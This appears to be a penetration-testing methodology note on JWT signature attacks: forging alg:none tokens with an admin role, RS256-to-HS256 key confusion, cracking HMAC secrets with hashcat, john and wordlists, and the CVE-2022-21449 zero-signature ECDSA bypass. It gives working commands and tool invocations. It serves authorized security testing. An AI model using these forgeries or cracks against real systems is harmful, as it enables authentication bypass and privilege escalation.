# JWT signature and algorithm policy

Read for unsigned-token acceptance, asymmetric/HMAC key confusion, weak HMAC keys, or ECDSA verification bypass. Confirm the configured algorithm policy first. Status and limits: see the named record in the [verification registry](../../solve/verification.json). Records: `jwt-algorithm-policy`, `jwt-key-confusion`.

## 2. ATTACK 1 — ALGORITHM NONE (alg:none)

A candidate arises when an application that requires signed tokens accepts an unsecured token. The registered `none` identifier is case-sensitive; alternative casing and a missing final separator are malformed negative controls, not equivalent valid encodings. An explicitly permitted unsecured profile needs separate policy analysis. [RFC 8725 sections 2.1 and 3.1–3.2](https://www.rfc-editor.org/rfc/rfc8725.html).

```bash
# Burp JWT Editor / python-jwt attack:
# Step 1: Decode header
# Inspect the original header; decoding does not validate it.

# Step 2: Create new header
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-'

# Step 3: Modify payload (e.g., role → admin):
echo -n '{"userId":1234,"role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-'

# Step 4: Construct token with empty signature:
HEADER.PAYLOAD.
# Malformed negative control (not a compact JWS with an empty signature):
HEADER.PAYLOAD
```

**Tool (jwt_tool)**:
```bash
python3 jwt_tool.py JWT_TOKEN -X a
# → automatically generates alg:none variants
```


## 3. ATTACK 2 — RS256 TO HS256 KEY CONFUSION

**Prerequisites:** the same verification path must wrongly allow an HMAC algorithm with the RSA public-key bytes as its HMAC secret. RS256 use or public-key visibility alone does not establish this bug. A TLS certificate key may differ from the token-signing key; identify the actual verifier key and encoding. [RFC 8725 sections 2.1 and 3.1](https://www.rfc-editor.org/rfc/rfc8725.html).
- Server's public key is often discoverable (JWKS endpoint, `/certs`, source code)
- Attack: tell server "this is HS256" → server verifies HS256 HMAC using **the public key as secret**

```bash
# Step 1: Obtain public key (PEM format)
# From: /api/.well-known/jwks.json → convert to PEM
# From: /certs endpoint
# From: OpenSSL extraction from HTTPS cert

# Step 2: Use jwt_tool to sign with HS256 using public key as secret:
python3 jwt_tool.py JWT_TOKEN -X k -pk public_key.pem

# Step 3: Manually:
# Modify header: {"alg":"HS256","typ":"JWT"}
# Sign entire header.payload with HMAC-SHA256 using PEM public key bytes
```


## 4. ATTACK 3 — JWT SECRET BRUTE FORCE

For an in-scope captured HMAC token with a plausibly weak key, use a bounded offline dictionary. No remote authentication loop is needed. A matching signature must be independently checked against the token; key recovery and permission impact are separate claims. Commands below are tool/version-specific examples, not runtime-validated here.

```bash
# hashcat (fast):
hashcat -a 0 -m 16500 "JWT_TOKEN_HERE" /usr/share/wordlists/rockyou.txt

# john:
echo "JWT_TOKEN_HERE" > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt

# jwt_tool:
python3 jwt_tool.py JWT_TOKEN -C -d /path/to/wordlist.txt
```

**Common weak secrets to test manually**:
```
secret, password, 123456, qwerty, changeme, your-256-bit-secret,
APP_NAME, app_name, production, jwt_secret, SECRET_KEY
```


## ECDSA zero-signature acceptance (CVE-2022-21449, "psychic signatures")

Java 15–18 before the April 2022 Critical Patch Update omitted the ECDSA verification checks that r and s must both be ≥ 1 and < n: an all-zero signature verifies as valid for any message and any public key when the runtime delegates ECDSA to the JCA provider. The same flaw forges SAML assertions, OIDC id_tokens, TLS certificates, and WebAuthn assertions on affected runtimes.

**Test (candidate — verify against target Java version):**

1. Capture a baseline JWT signed with ES256/ES384/ES512 and confirm the verifier requires that algorithm (RS256/HS256 targets are unaffected).
2. Replace the signature segment with base64url of all-zero bytes of the algorithm's length (ES256 → 64 × 0x00; JWTs use raw IEEE P1363 encoding); keep header and payload unchanged.
3. Acceptance of the blank signature = unpatched Java verifier; correct rejection proves the checks exist.

Sources: Neil Madden (discoverer) — <https://neilmadden.blog/2022/04/19/psychic-signatures-in-java/> ; OpenJDK advisory — <https://openjdk.java.net/groups/vulnerability/advisories/2022-04-19> ; GHSA-cj8x-r9fp-q656 — <https://github.com/advisories/GHSA-cj8x-r9fp-q656>
